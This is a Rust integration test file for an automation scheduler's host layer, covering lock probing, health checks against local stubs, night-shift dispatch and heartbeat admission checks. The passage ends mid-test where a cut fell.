//! The real machine's probes.

mod common;

use ragon_automations_sched::engine::SessionPool;
use ragon_automations_sched::host;

#[cfg(target_os = "linux")]
#[test]
fn a_held_lock_is_seen_without_taking_it() {
    use std::os::unix::io::AsRawFd;
    let dir = tempfile::TempDir::new().unwrap();
    let path = dir.path().join("runner.lock");
    let file = std::fs::File::create(&path).unwrap();
    assert_eq!(host::lock_held(&path), Some(false));
    // SAFETY: flock on a descriptor this test owns.
    assert_eq!(unsafe { libc::flock(file.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) }, 0);
    assert_eq!(host::lock_held(&path), Some(true));
    drop(file);
    assert!(common::soon(|| host::lock_held(&path) == Some(false)));
}

#[cfg(unix)]
#[test]
fn only_one_scheduler_holds_a_store() {
    let dir = tempfile::TempDir::new().unwrap();
    let path = dir.path().join("ragon-automations/.scheduler.lock");
    let first = host::acquire_instance_lock(&path).expect("the first takes it");
    assert!(host::acquire_instance_lock(&path).is_none(), "a second loop on the store waits");
    drop(first);
    assert!(common::soon(|| host::acquire_instance_lock(&path).is_some()));
}

#[test]
fn the_model_probe_uses_the_port_in_the_configured_url() {
    use std::io::{BufRead, BufReader, Write};
    use std::net::{Ipv4Addr, TcpListener};
    use std::time::{Duration, Instant};

    let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
    let address = listener.local_addr().unwrap();
    listener.set_nonblocking(true).unwrap();
    std::thread::scope(|scope| {
        let server = scope.spawn(|| {
            let deadline = Instant::now() + Duration::from_secs(5);
            let mut socket = loop {
                match listener.accept() {
                    Ok((socket, _)) => break socket,
                    Err(err) if err.kind() == std::io::ErrorKind::WouldBlock && Instant::now() < deadline => {
                        std::thread::sleep(Duration::from_millis(10));
                    }
                    Err(err) => panic!("model probe did not connect: {err}"),
                }
            };
            socket.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
            let mut request = String::new();
            BufReader::new(&socket).read_line(&mut request).unwrap();
            assert_eq!(request.trim_end(), "GET /health HTTP/1.1");
            socket.write_all(b"HTTP/1.1 401 Unauthorized\r\nContent-Length: 0\r\n\r\n").unwrap();
        });
        assert!(host::model_answers(&format!("http://{address}"), 1, &[], std::path::Path::new("no-node.json")));
        server.join().unwrap();
    });
}

#[cfg(target_os = "linux")]
#[test]
fn the_launched_scheduler_retains_a_due_occurrence_until_the_sibling_is_executable() {
    the_launched_scheduler_runs_a_due_occurrence(Primary::Configured);
}

/// A client with nothing configured: its automations call the primary it remembers, by address
/// (ragon-tracker #1111). Before, they called this computer's own port 8000, where nothing listens.
#[cfg(target_os = "linux")]
#[test]
fn a_clients_automations_call_the_primary_it_remembers() {
    the_launched_scheduler_runs_a_due_occurrence(Primary::Remembered);
}

/// A client that remembers none, started from a session of `ragon`: the launcher picked the primary
/// for that session, and nothing else names it.
#[cfg(target_os = "linux")]
#[test]
fn a_clients_automations_call_the_primary_of_the_session() {
    the_launched_scheduler_runs_a_due_occurrence(Primary::OfTheSession);
}

/// What tells the scheduler where the model is.
#[cfg(target_os = "linux")]
#[derive(Clone, Copy, PartialEq)]
enum Primary {
    Configured,
    Remembered,
    OfTheSession,
}

#[cfg(target_os = "linux")]
fn the_launched_scheduler_runs_a_due_occurrence(primary: Primary) {
    use std::io::{BufRead, BufReader, Write};
    use std::net::{Ipv4Addr, TcpListener};
    use std::os::unix::fs::PermissionsExt;
    use std::process::{Child, Command};
    use std::time::{Duration, Instant};

    use ragon_automations::{AutomationStore, RunState, SchedulerState};
    use ragon_automations_sched::serve::now_ms;

    struct SchedulerProcess(Child);
    impl Drop for SchedulerProcess {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    let dir = tempfile::TempDir::new().unwrap();
    let codex_home = dir.path().join("store");
    let store = AutomationStore::new(codex_home.clone());
    let fixture = store.automation_toml_path("due");
    let due = now_ms().div_euclid(1_000) * 1_000 - 5_000;
    let created = due - 3_600_000;
    let checkpoint = SchedulerState {
        last_tick_ms: Some(due - 1_000),
        next_due_ms: [("due".to_string(), Some(due))].into(),
    };
    std::fs::create_dir_all(fixture.parent().unwrap()).unwrap();
    std::fs::write(
        fixture,
        format!(r#"version = 1
id = "due"
kind = "cron"
name = "Due scheduler fixture"
prompt = "synthetic input"
status = "ACTIVE"
rrule = "RRULE:FREQ=HOURLY"
cwds = []
created_at = {created}
updated_at = {created}
"#),
    )
    .unwrap();
    assert!(store.list().unwrap()[0].validation_error.is_none());
    store.save_scheduler_state(&checkpoint).unwrap();

    let scheduler_binary = dir.path().join("ragon-automations-serve");
    std::fs::copy(env!("CARGO_BIN_EXE_ragon-automations-serve"), &scheduler_binary).unwrap();
    let runner = dir.path().join(host::RUNNER_NAME);
    common::script(&runner, 0o644, r#"#!/bin/sh
set -eu
printf '%s' "$DREAMFERENCE_VLLM_HOST" > "$CODEX_HOME/called"
run_file="$CODEX_HOME/ragon-automations/$RAGON_AUTOMATION_ID/runs/$1.json"
sed 's/"state"[[:space:]]*:[[:space:]]*"starting"/"state": "done"/' "$run_file" > "$run_file.tmp"
mv "$run_file.tmp" "$run_file"
"#);

    let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
    listener.set_nonblocking(true).unwrap();
    let address = listener.local_addr().unwrap();
    let node = format!(r#"{{"node": "n", "address": "{}", "model_port": {}}}"#, address.ip(), address.port());
    let named = match primary {
        Primary::Configured => Some(("DREAMFERENCE_VLLM_HOST", format!("http://{address}/"))),
        Primary::Remembered => {
            std::fs::write(codex_home.join("node.json"), node).unwrap();
            None
        }
        Primary::OfTheSession => Some(("RAGON_SESSION_NODE", node)),
    };
    // The copy above leaves a write descriptor open for a moment; a fork in a sibling test thread
    // can carry it across exec, so a spawn of the fresh binary may see ETXTBSY. Retry briefly.
    let launch = || {
        let give_up = Instant::now() + Duration::from_secs(5);
        loop {
            match Command::new(&scheduler_binary)
                .env_clear()
                .env("HOME", dir.path())
                .env("CODEX_HOME", &codex_home)
                .envs(named.clone())
                .env("PATH", "/usr/bin:/bin")
                .spawn()
            {
                Ok(child) => break SchedulerProcess(child),
                Err(err) if err.kind() == std::io::ErrorKind::ExecutableFileBusy && Instant::now() < give_up => {
                    std::thread::sleep(Duration::from_millis(20));
                }
                Err(err) => panic!("scheduler did not start: {err}"),
            }
        }
    };
    let mut scheduler = launch();
    let deadline = Instant::now() + Duration::from_secs(5);
    let status = loop {
        if let Some(status) = scheduler.0.try_wait().unwrap() {
            break status;
        }
        assert!(Instant::now() < deadline, "scheduler did not refuse the 0644 sibling");
        std::thread::sleep(Duration::from_millis(25));
    };
    assert_eq!(status.code(), Some(1));
    assert_eq!(store.load_scheduler_state().unwrap(), checkpoint);
    assert!(store.list_runs(Some("due"), None).unwrap().is_empty());

    std::fs::set_permissions(&runner, std::fs::Permissions::from_mode(0o755)).unwrap();
    let mut scheduler = launch();
    let deadline = Instant::now() + Duration::from_secs(5);
    let mut socket = loop {
        match listener.accept() {
            Ok((socket, _)) => break socket,
            Err(err) if err.kind() == std::io::ErrorKind::WouldBlock && Instant::now() < deadline => {
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(err) => panic!("scheduler did not check model health: {err}"),
        }
    };
    socket.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
    let mut reader = BufReader::new(&mut socket);
    let mut request = String::new();
    reader.read_line(&mut request).unwrap();
    assert_eq!(request.trim_end(), "GET /health HTTP/1.1");
    loop {
        request.clear();
        if reader.read_line(&mut request).unwrap() == 0 || request == "\r\n" {
            break;
        }
    }
    // Match the launched engine: health says ok and metrics gives the allocated pool.
    let reply: &[u8] = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok";
    socket.write_all(reply).unwrap();
    drop(socket);
    let again = listener.try_clone().unwrap();
    let _answering = std::thread::spawn(move || {
        let until = Instant::now() + Duration::from_secs(20);
        while Instant::now() < until {
            match again.accept() {
                Ok((mut extra, _)) => {
                    extra.set_nonblocking(false).unwrap();
                    extra.set_read_timeout(Some(Duration::from_millis(500))).unwrap();
                    let mut seen = [0u8; 512];
                    let n = std::io::Read::read(&mut extra, &mut seen).unwrap_or(0);
                    if seen[..n].starts_with(b"GET /metrics ") {
                        let _ = extra.write_all(&ok_reply(b"ragon:sessions{model_name=\"fixture\"} 3.000000\n"));
                    } else {
                        let _ = extra.write_all(reply);
                    }
                }
                Err(_) => std::thread::sleep(Duration::from_millis(25)),
            }
        }
    });

    let wait_for_tick = |scheduler: &mut SchedulerProcess, previous: i64, timeout: Duration| {
        let deadline = Instant::now() + timeout;
        loop {
            let state = store.load_scheduler_state().unwrap();
            if let Some(tick) = state.last_tick_ms.filter(|tick| *tick > previous) {
                break tick;
            }
            assert!(scheduler.0.try_wait().unwrap().is_none(), "scheduler exited before a tick");
            assert!(Instant::now() < deadline, "scheduler did not persist a newer tick");
            std::thread::sleep(Duration::from_millis(50));
        }
    };
    let first = wait_for_tick(&mut scheduler, due, Duration::from_secs(5));
    wait_for_tick(&mut scheduler, first, Duration::from_secs(20));
    let runs = store.list_runs(Some("due"), None).unwrap();
    assert_eq!(runs.len(), 1, "{runs:?}");
    assert_eq!(runs[0].state, RunState::Done);
    assert_eq!(runs[0].scheduled_at_ms, due);
    let slash = if primary == Primary::Configured { "/" } else { "" };
    let expected = format!("http://{address}{slash}");
    assert_eq!(std::fs::read_to_string(codex_home.join("called")).unwrap(), expected);
}

#[test]
fn a_missing_project_is_named() {
    use ragon_automations::{AutomationCreate, AutomationFile, AutomationKind, AutomationStatus};
    use ragon_automations_sched::engine::Machine;
    let dir = tempfile::TempDir::new().unwrap();
    let machine = host::HostMachine::new(dir.path(), dir.path());
    let make = |cwd: String| {
        AutomationFile::new(
            AutomationCreate {
                id: Some("p".to_string()),
                kind: AutomationKind::Cron,
                name: "p".to_string(),
                prompt: "x".to_string(),
                status: AutomationStatus::Active,
                rrule: "RRULE:FREQ=DAILY".to_string(),
                cwds: vec![cwd],
                model: None,
                reasoning_effort: None,
                target_thread_id: None,
                destination: None,
                extra: Default::default(),
            },
            0,
        )
        .unwrap()
    };
    assert!(machine.project_problem(&make(dir.path().to_string_lossy().into_owned())).is_none());
    let missing = dir.path().join("gone").to_string_lossy().into_owned();
    assert_eq!(machine.project_problem(&make(missing.clone())), Some(format!("project not found: {missing}")));
}

#[cfg(unix)]
#[test]
fn host_machine_dispatches_night_template_queue_and_night_window_in_separate_slot() {
    use std::time::{Duration, Instant};

    use ragon_automations::{
        AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, AutomationStore, NightRole, RunRecord, RunState, Sidecar, SidecarKind,
    };
    use ragon_automations_sched::engine::Machine;

    let dir = tempfile::TempDir::new().unwrap();
    let codex_home = dir.path().join("ragon-home");
    let repo = dir.path().join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    let store = AutomationStore::new(&codex_home);

    let ragon_stub = dir.path().join("ragon-stub");
    let ragon_log = dir.path().join("ragon-calls.log");
    common::script(&ragon_stub, 0o755, &format!(
            "#!/bin/sh\nset -eu\nprintf '%s|' \"$(pwd)\" >> '{}'\nprintf '%s\\n' \"$*\" >> '{}'\necho 'Queued 20261205-0100-abc on branch night/20261205-0100-abc, from deadbeef.'\n",
            ragon_log.display(),
            ragon_log.display()
        ));

    let admin_stub = dir.path().join("admin-stub");
    let admin_log = dir.path().join("admin-calls.log");
    common::script(&admin_stub, 0o755, &format!(
            "#!/bin/sh\nset -eu\nprintf '%s|%s|%s\\n' \"$*\" \"${{RAGON_AUTOMATION_ID:-}}\" \"${{RAGON_AUTOMATION_RUN_ID:-}}\" > '{}'\nsleep 0.2\n",
            admin_log.display()
        ));

    let cron_runner = dir.path().join("cron-stub");
    common::script(&cron_runner, 0o755, "#!/bin/sh\nsleep 0.2\n");

    let mut machine = host::HostMachine::new(dir.path(), &codex_home)
        .with_runner(vec![cron_runner.into_os_string()])
        .with_ragon_bin(ragon_stub)
        .with_night_admin(vec![admin_stub.into_os_string()]);

    let now = 1_796_432_400_000_i64; // 2026-12-05T01:00:00Z
    let tmpl_file = AutomationFile::new(
        AutomationCreate {
            id: Some("r112233445566".to_string()),
            kind: AutomationKind::Cron,
            name: "Nightly test".to_string(),
            prompt: "Fix flaky suite".to_string(),
            status: AutomationStatus::Active,
            rrule: "FREQ=DAILY;BYHOUR=1;BYMINUTE=0".to_string(),
            cwds: vec![repo.to_string_lossy().into_owned()],
            model: None,
            reasoning_effort: None,
            target_thread_id: None,
            destination: None,
            extra: Default::default(),
        },
        now - 60_000,
    )
    .unwrap();
    let tmpl_sc = Sidecar {
        kind: Some(SidecarKind::Night),
        role: Some(NightRole::Template),
        test: Some("pytest -q".to_string()),
        best_of: Some(3),
        ..Sidecar::default()
    };
    store.create(&tmpl_file, Some(&tmpl_sc)).unwrap();
    let tmpl_rec = RunRecord::starting("run-tmpl-1", "r112233445566", now, now, Some("local".to_string()));
    store.save_run(&tmpl_rec).unwrap();
    machine.start(&tmpl_file, &tmpl_sc, &tmpl_rec).unwrap();

    let saved_tmpl_run = store.load_run("r112233445566", "run-tmpl-1").unwrap();
    assert_eq!(saved_tmpl_run.state, RunState::Done);
    assert_eq!(saved_tmpl_run.night_task_id.as_deref(), Some("20261205-0100-abc"));
    assert!(saved_tmpl_run.archived && !saved_tmpl_run.findings);
    assert!(store.load("r112233445566").unwrap().sidecar.last_queued.is_some());
    let logged_ragon = std::fs::read_to_string(&ragon_log).unwrap();
    assert!(logged_ragon.contains("night add --test pytest -q --best-of 3 -- Fix flaky suite"), "{logged_ragon}");

    // Starting the night-shift window occupies the night slot (`running(true) == 1`) while
    // leaving the cron/heartbeat slot (`running(false) == 0`) free.
    let win_file = AutomationFile::new(
        AutomationCreate {
            id: Some("night-shift".to_string()),
            kind: AutomationKind::Cron,
            name: "Night Shift".to_string(),
            prompt: "Run queued Night Shift tasks.".to_string(),
            status: AutomationStatus::Active,
            rrule: "FREQ=DAILY;BYHOUR=1;BYMINUTE=0".to_string(),
            cwds: Vec::new(),
            model: None,
            reasoning_effort: None,
            target_thread_id: None,
            destination: None,
            extra: Default::default(),
        },
        now - 60_000,
    )
    .unwrap();
    let win_sc = Sidecar {
        kind: Some(SidecarKind::Night),
        role: Some(NightRole::Window),
        window_end: Some("07:00".to_string()),
        ..Sidecar::default()
    };
    store.create(&win_file, Some(&win_sc)).unwrap();
    let win_rec = RunRecord::starting("run-win-1", "night-shift", now, now, Some("local".to_string()));
    store.save_run(&win_rec).unwrap();
    machine.start(&win_file, &win_sc, &win_rec).unwrap();
    assert_eq!(machine.running(true), 1);
    assert_eq!(machine.running(false), 0);

    let deadline = Instant::now() + Duration::from_secs(5);
    while machine.running(true) > 0 && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(25));
        machine.refresh();
    }
    assert_eq!(machine.running(true), 0);
    let logged_admin = std::fs::read_to_string(&admin_log).unwrap();
    assert_eq!(logged_admin.trim(), "night run --until 07:00|night-shift|run-win-1");
    // AU-4: a window with no `window_end` ends at the automation default 08:00 (20:00-08:00), not
    // Night Shift's own 01:00-07:00; Night Shift keeps its own best-of-3 (no `--best-of` in the argv).
    assert_eq!(Sidecar { window_end: None, ..win_sc.clone() }.effective_window_end(), Some("08:00"));
    assert_eq!(Sidecar { window_end: Some("  ".into()), ..win_sc.clone() }.effective_window_end(), Some("08:00"));
    assert_eq!(win_sc.effective_window_end(), Some("07:00"));
    std::fs::remove_file(&admin_log).unwrap();
    let bare = Sidecar { window_end: None, ..win_sc.clone() };
    let bare_rec = RunRecord::starting("run-win-2", "night-shift", now, now, Some("local".to_string()));
    store.save_run(&bare_rec).unwrap();
    machine.start(&win_file, &bare, &bare_rec).unwrap();
    let deadline = Instant::now() + Duration::from_secs(5);
    while machine.running(true) > 0 && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(25));
        machine.refresh();
    }
    let bare_log = std::fs::read_to_string(&admin_log).unwrap();
    assert_eq!(bare_log.trim(), "night run --until 08:00|night-shift|run-win-2");
    let settled_win = store.load_run("night-shift", "run-win-1").unwrap();
    assert_eq!(settled_win.state, RunState::Done);
    assert!(settled_win.archived);
}

#[test]
fn the_lsof_answer_of_a_mac_is_read_without_taking_the_lock() {
    // A process id on stdout is a holder; exit 1 and nothing is "nobody has it open"; anything else cannot tell.
    assert_eq!(host::lsof_lock_state(Some(0), "4242\n"), Some(true));
    assert_eq!(host::lsof_lock_state(Some(0), "4242\n77\n"), Some(true));
    assert_eq!(host::lsof_lock_state(Some(1), ""), Some(false));
    assert_eq!(host::lsof_lock_state(Some(1), "\n"), Some(false));
    assert_eq!(host::lsof_lock_state(Some(0), ""), None);
    assert_eq!(host::lsof_lock_state(Some(0), "lsof: WARNING: can't stat() fuse\n"), None);
    assert_eq!(host::lsof_lock_state(Some(2), "4242\n"), None);
    assert_eq!(host::lsof_lock_state(Some(127), ""), None);
    assert_eq!(host::lsof_lock_state(None, "4242\n"), None);
}

#[test]
fn a_mac_also_watches_the_older_lock_file_its_bench_scripts_take() {
    let home = std::path::Path::new("/home/u");
    assert_eq!(host::gpu_lock_files(home, false), vec![home.join(".ragon-gpu.lock")]);
    assert_eq!(host::gpu_lock_files(home, true), vec![home.join(".ragon-gpu.lock"), home.join("ragon-gpu.lock")]);
}

#[cfg(target_os = "linux")]
#[test]
fn probing_a_free_lock_leaves_it_free_for_a_real_holder() {
    use std::os::unix::io::AsRawFd;
    let dir = tempfile::TempDir::new().unwrap();
    let path = dir.path().join(".ragon-gpu.lock");
    std::fs::File::create(&path).unwrap();
    for _ in 0..50 {
        assert_eq!(host::lock_held(&path), Some(false));
        let holder = std::fs::File::open(&path).unwrap();
        // SAFETY: flock on a descriptor this test owns.
        assert_eq!(unsafe { libc::flock(holder.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) }, 0, "a probe must never make a real `flock -n` fail");
        // Closing is not enough: a child another test starts right now has a copy of the descriptor until its exec.
        // SAFETY: as above.
        assert_eq!(unsafe { libc::flock(holder.as_raw_fd(), libc::LOCK_UN) }, 0);
    }
}

#[test]
fn a_bounded_read_keeps_a_body_at_the_limit_and_refuses_one_past_it() {
    assert_eq!(host::read_bounded(&b"abcd"[..], 4).as_deref(), Some("abcd"));
    assert_eq!(host::read_bounded(&b"abcde"[..], 4), None);
    assert_eq!(host::read_bounded(&[0xff, 0xfe][..], 4), None, "not text");
}

#[cfg(unix)]
#[test]
fn host_machine_heartbeat_admission_checks_mid_turn_owner_remote_session_and_thread_slot() {
    use std::io::{BufRead, BufReader, Read, Write};
    use std::os::unix::net::UnixListener;
    use std::sync::{Arc, Mutex};

    use ragon_automations::{
        AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, AutomationStore,
        RunRecord, Sidecar,
    };
    use ragon_automations_sched::engine::Machine;
    use serde_json::{Value, json};

    let dir = tempfile::TempDir::new().unwrap();
    let home = dir.path().join("home");
    let codex_home = home.join(".ragon");
    std::fs::create_dir_all(codex_home.join("web")).unwrap();
    std::fs::write(
        codex_home.join("web/served-account.json"),
        r#"{"user_id": "acct-owner"}"#,
    )
    .unwrap();
    std::fs::create_dir_all(home.join(".config/dreamference")).unwrap();
    std::fs::write(home.join(".config/dreamference/node-id"), "node-a\n").unwrap();

    // Seed an archived rollout and a foreign sync-hub rollout.
    std::fs::create_dir_all(codex_home.join("archived_sessions")).unwrap();
    std::fs::write(
        codex_home.join("archived_sessions/rollout-2026-12-06T10-00-00-thr-archived.jsonl"),
        "{}\n",
    )
    .unwrap();
    std::fs::create_dir_all(codex_home.join("sync/hub/rollouts")).unwrap();
    std::fs::write(
        codex_home.join("sync/hub/rollouts/r1.json"),
        r#"{"thread": "thr-foreign-sync", "device": "laptop-b", "length": 10}"#,
    )
    .unwrap();

    // Stand-in WebSocket app-server on a Unix socket.
    let sock_path = dir.path().join("app-server.sock");
    let listener = UnixListener::bind(&sock_path).unwrap();
    listener.set_nonblocking(true).unwrap();
    let stop = Arc::new(Mutex::new(false));
    let stop_bg = stop.clone();
    let codex_home_bg = codex_home.clone();
    let ws_thread = std::thread::spawn(move || {
        while !*stop_bg.lock().unwrap() {
            let Ok((stream, _)) = listener.accept() else {
                std::thread::sleep(std::time::Duration::from_millis(10));
                continue;
            };
            // BSD and macOS hand the accepted socket the listener's non-blocking mode; Linux does not.
            stream.set_nonblocking(false).unwrap();
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            let mut writer = stream;
            loop {
                let mut line = String::new();
                if reader.read_line(&mut line).unwrap_or(0) == 0 || line == "\r\n" {
                    break;
                }
            }
            let _ = writer.write_all(
                b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n",
            );
            let _ = writer.flush();

            loop {
                let mut h = [0u8; 2];
                if reader.read_exact(&mut h).is_err() {
                    break;
                }
                let opcode = h[0] & 0x0f;
                let masked = (h[1] & 0x80) != 0;
                let mut len = (h[1] & 0x7f) as usize;
                if len == 126 {
                    let mut ext = [0u8; 2];
                    if reader.read_exact(&mut ext).is_err() {
                        break;
                    }
                    len = u16::from_be_bytes(ext) as usize;
                }
                let mut mask = [0u8; 4];
                if masked && reader.read_exact(&mut mask).is_err() {
                    break;
                }
                let mut payload = vec![0u8; len];
                if reader.read_exact(&mut payload).is_err() {
                    break;
                }
                if masked {
                    for (i, b) in payload.iter_mut().enumerate() {
                        *b ^= mask[i & 3];
                    }
                }
                if opcode == 0x8 {
                    break;
                }
                let Ok(msg) = serde_json::from_slice::<Value>(&payload) else { continue };
                let Some(id) = msg.get("id").cloned() else { continue };
                let method = msg.get("method").and_then(Value::as_str).unwrap_or("");
                let resp = match method {
                    "initialize" => json!({"id": id, "result": {"userAgent": "ws-stub"}}),
                    "thread/read" => {
                        let tid = msg.pointer("/params/threadId").and_then(Value::as_str).unwrap_or("");
                        match tid {
                            "thr-active" => json!({
                                "id": id,
                                "result": {"thread": {"id": tid, "status": {"type": "active", "activeFlags": []}}}
                            }),
                            "thr-remote" => json!({
                                "id": id,
                                "result": {"thread": {
                                    "id": tid,
                                    "status": {"type": "idle"},
                                    "environments": [{"environmentId": "remote-box", "cwd": "/repo", "runtimeWorkspaceRoots": []}]
                                }}
                            }),
                            "thr-other-user" => json!({
                                "id": id,
                                "result": {"thread": {
                                    "id": tid,
                                    "status": {"type": "idle"},
                                    "owner": "acct-intruder"
                                }}
                            }),
                            "thr-outside-path" => json!({
                                "id": id,
                                "result": {"thread": {
                                    "id": tid,
                                    "status": {"type": "idle"},
                                    "path": "/tmp/other-user/.ragon/sessions/rollout-thr.jsonl"
                                }}
                            }),
                            "thr-ok" => json!({
                                "id": id,
                                "result": {"thread": {
                                    "id": tid,
                                    "status": {"type": "idle"},
                                    "owner": "acct-owner",
                                    "environments": [{"environmentId": "local", "cwd": "/repo", "runtimeWorkspaceRoots": []}],
                                    "path": codex_home_bg.join("sessions/2026/12/06/rollout-thr-ok.jsonl")
                                }}
                            }),
                            _ => json!({"id": id, "error": {"code": -32000, "message": "thread not found"}}),
                        }
                    }
                    _ => json!({"id": id, "result": {}}),
                };
                let bytes = resp.to_string().into_bytes();
                let mut frame = vec![0x81u8];
                if bytes.len() < 126 {
                    frame.push(bytes.len() as u8);
                } else {
                    frame.push(126);
                    frame.extend_from_slice(&(bytes.len() as u16).to_be_bytes());
                }
                frame.extend_from_slice(&bytes);
                let _ = writer.write_all(&frame);
                let _ = writer.flush();
            }
        }
    });

    let runner_stub = dir.path().join("hb-runner");
    common::script(&runner_stub, 0o755, "#!/bin/sh\nsleep 0.25\n");

    let mut machine = host::HostMachine::new(&home, &codex_home)
        .with_app_server_socket(Some(sock_path))
        .with_runner(vec![runner_stub.into_os_string()]);

    let hb_for = |id: &str, tid: &str| {
        AutomationFile::new(
            AutomationCreate {
                id: Some(id.to_string()),
                kind: AutomationKind::Heartbeat,
                name: id.to_string(),
                prompt: "Check thread.".to_string(),
                status: AutomationStatus::Active,
                rrule: "FREQ=MINUTELY;INTERVAL=5".to_string(),
                cwds: Vec::new(),
                model: None,
                reasoning_effort: None,
                target_thread_id: Some(tid.to_string()),
                destination: Some("thread".to_string()),
                extra: Default::default(),
            },
            1_796_000_000_000,
        )
        .unwrap()
    };

    assert!(machine.thread_mid_turn("thr-active"));
    assert!(!machine.thread_mid_turn("thr-ok"));
    assert_eq!(
        machine.launch_blocker(&hb_for("hb1", "thr-archived"), &Sidecar::default()).as_deref(),
        Some("target thread is archived")
    );
    assert!(
        machine
            .launch_blocker(&hb_for("hb2", "thr-foreign-sync"), &Sidecar::default())
            .as_deref()
            .is_some_and(|m| m.contains("owned by another device"))
    );
    assert!(
        machine
            .launch_blocker(&hb_for("hb3", "thr-remote"), &Sidecar::default())
            .as_deref()
            .is_some_and(|m| m.contains("remote-session"))
    );
    assert!(
        machine
            .launch_blocker(&hb_for("hb4", "thr-other-user"), &Sidecar::default())
            .as_deref()
            .is_some_and(|m| m.contains("owner mismatch"))
    );
    assert!(
        machine
            .launch_blocker(&hb_for("hb5", "thr-outside-path"), &Sidecar::default())
            .as_deref()
            .is_some_and(|m| m.contains("outside this user's home"))
    );
    assert!(
        machine
            .launch_blocker(
                &hb_for("hb6", "thr-ok"),
                &Sidecar { node: Some("node-b".to_string()), ..Sidecar::default() }
            )
            .as_deref()
            .is_some_and(|m| m.contains("owned by node-b"))
    );
    assert!(machine.launch_blocker(&hb_for("hb-ok", "thr-ok"), &Sidecar::default()).is_none());

    // Starting a heartbeat tracks `thread_running("thr-ok")` until the child exits.
    let store = AutomationStore::new(&codex_home);
    let ok_file = hb_for("hb-ok", "thr-ok");
    store.create(&ok_file, None).unwrap();
    let rec = RunRecord::starting("run-hb-1", "hb-ok", 100, 100, Some("node-a".to_string()));
    store.save_run(&rec).unwrap();
    machine.start(&ok_file, &Sidecar::default(), &rec).unwrap();
    assert!(machine.thread_running("thr-ok"));
    assert!(!machine.thread_running("thr-other"));

    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while machine.thread_running("thr-ok") && std::time::Instant::now() < deadline {
        std::thread::sleep(std::time::Duration::from_millis(25));
        machine.refresh();
    }
    assert!(!machine.thread_running("thr-ok"));

    *stop.lock().unwrap() = true;
    let _ = ws_thread.join();
}

#[test]
fn host_machine_heartbeat_skips_with_no_live_app_server_when_the_socket_is_absent_or_stale() {
    use ragon_automations::{
        AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, Sidecar,
    };
    use ragon_automations_sched::engine::Machine;

    let dir = tempfile::TempDir::new().unwrap();
    let home = dir.path().join("home");
    let codex_home = home.join(".ragon");
    std::fs::create_dir_all(&codex_home).unwrap();
    std::fs::create_dir_all(home.join(".config/dreamference")).unwrap();
    std::fs::write(home.join(".config/dreamference/node-id"), "node-a\n").unwrap();

    let file = AutomationFile::new(
        AutomationCreate {
            id: Some("hb-nosock".to_string()),
            kind: AutomationKind::Heartbeat,
            name: "hb".to_string(),
            prompt: "Check thread.".to_string(),
            status: AutomationStatus::Active,
            rrule: "FREQ=MINUTELY;INTERVAL=5".to_string(),
            cwds: Vec::new(),
            model: None,
            reasoning_effort: None,
            target_thread_id: Some("thr-ok".to_string()),
            destination: Some("thread".to_string()),
            extra: Default::default(),
        },
        1_796_000_000_000,
    )
    .unwrap();

    // Absent socket.
    let absent = dir.path().join("absent.sock");
    let machine = host::HostMachine::new(&home, &codex_home).with_app_server_socket(Some(absent));
    assert_eq!(
        machine.launch_blocker(&file, &Sidecar::default()).as_deref(),
        Some("no live app-server")
    );
    assert!(!machine.thread_mid_turn("thr-ok"));

    // Stale socket: the file exists, nobody listens.
    let stale = dir.path().join("stale.sock");
    #[cfg(unix)]
    drop(std::os::unix::net::UnixListener::bind(&stale).unwrap());
    // Off Unix the file holds the loopback port, beside its token.
    #[cfg(not(unix))]
    {
        let port = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap().local_addr().unwrap().port();
        std::fs::write(&stale, port.to_string()).unwrap();
        std::fs::write(stale.with_extension("token"), "t").unwrap();
    }
    assert!(stale.exists());
    let machine = host::HostMachine::new(&home, &codex_home).with_app_server_socket(Some(stale));
    assert_eq!(
        machine.launch_blocker(&file, &Sidecar::default()).as_deref(),
        Some("no live app-server")
    );
}

#[test]
fn heartbeat_blocker_pauses_a_heartbeat_whose_thread_was_archived_outside_the_web_server() {
    use ragon_automations::{
        AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, AutomationStore, Sidecar,
    };
    use ragon_automations_sched::engine::Machine;

    let dir = tempfile::TempDir::new().unwrap();
    let home = dir.path().join("home");
    let codex_home = home.join(".ragon");
    std::fs::create_dir_all(codex_home.join("archived_sessions")).unwrap();
    std::fs::create_dir_all(home.join(".config/dreamference")).unwrap();
    std::fs::write(home.join(".config/dreamference/node-id"), "node-a\n").unwrap();
    std::fs::write(
        codex_home.join("archived_sessions/rollout-2026-12-06T10-00-00-thr-gone.jsonl"),
        "{\"type\":\"session_meta\",\"payload\":{\"id\":\"thr-gone\"}}\n",
    )
    .unwrap();
    let file = AutomationFile::new(
        AutomationCreate {
            id: Some("hb-gone".to_string()),
            kind: AutomationKind::Heartbeat,
            name: "hb-gone".to_string(),
            prompt: "Check thread.".to_string(),
            status: AutomationStatus::Active,
            rrule: "FREQ=MINUTELY;INTERVAL=5".to_string(),
            cwds: Vec::new(),
            model: None,
            reasoning_effort: None,
            target_thread_id: Some("thr-gone".to_string()),
            destination: Some("thread".to_string()),
            extra: Default::default(),
        },
        1_796_000_000_000,
    )
    .unwrap();
    let store = AutomationStore::new(&codex_home);
    store.create(&file, None).unwrap();

    let machine = host::HostMachine::new(&home, &codex_home);
    assert_eq!(
        machine.launch_blocker(&file, &Sidecar::default()).as_deref(),
        Some("target thread is archived")
    );
    let saved = store.load("hb-gone").unwrap().file.unwrap();
